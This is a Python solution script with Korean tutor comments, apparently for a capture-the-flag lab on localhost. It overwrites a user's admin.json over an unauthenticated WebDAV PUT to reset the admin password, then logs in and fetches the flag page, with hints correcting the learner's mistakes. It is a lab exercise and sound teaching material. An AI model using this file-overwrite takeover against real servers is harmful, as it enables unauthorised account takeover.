import requests, hashlib, json

TARGET = "http://localhost:8080"

# 1. 새 비번(admin) 정하고 sha256 해시 만들기
# 8c6976e5b5410415bde908bd4dee15dfb167a9c873fc4bb8a81f6f2ab448a918
newpw = hashlib.sha256("admin".encode()).hexdigest()   # ▶ 정확해요 👍
print(newpw)

# 2. admin.json과 똑같은 모양의 딕셔너리 만들기 (로그인 검사 3개를 떠올려 보세요)
json_form = {"no": 0, "id": "admin", "password": f"{newpw}"}   # ▶ 모양 완벽 (f"{newpw}" 대신 그냥 newpw도 돼요)
print(json_form)

# 3. WebDAV의 "덮어쓰기" 요청으로 user 폴더의 그 파일에 보내기
#    상태 코드 출력해서 성공했는지 보기
res = requests.put(TARGET + "/user/admin.json", json.dumps(json_form))   # ★ 정답! 이제 JSON 글자로 저장돼요
# ▶ ⚠️ 딕셔너리를 그대로 넘기면 requests가 "폼 형식"으로 바꿔서 보내요.
#      실제로 파일에 저장되는 내용: no=0&id=admin&password=8c69...
#      이건 JSON이 아니라서 login.php의 json_decode가 읽지 못해요!
#      → import해 둔 json 모듈로 무엇을 하면 될까요?
print(res.status_code)

# 4. 그 파일을 GET으로 읽어서 정말 바뀌었는지 확인
check = requests.get(TARGET + "/user/admin.json")
print (check.text)   

# 5. 로그인 상태를 기억하는 방법으로 login.php에 로그인
session = requests.Session()
r = session.post(TARGET + "/login.php", data={'username': 'admin', 'password': 'admin'})
print(r.text)   # Hello admin 나오면 성공

# 6. 같은 상태로 플래그 페이지 열기
se = session.get(TARGET + "/flag.php")   # ◆ 정답! 👍
print(se.text)
# ★ ⚠️ 문제 2: flag.php는 아이디·비번을 안 받아요. 세션만 확인해요.
#      그래서 여기서 다시 보내 봤자 소용없고, 지금 상태론 403이 나와요.
#      → 5번과 "같은 브라우저 창"으로 그냥 페이지를 열기만(GET) 하면 돼요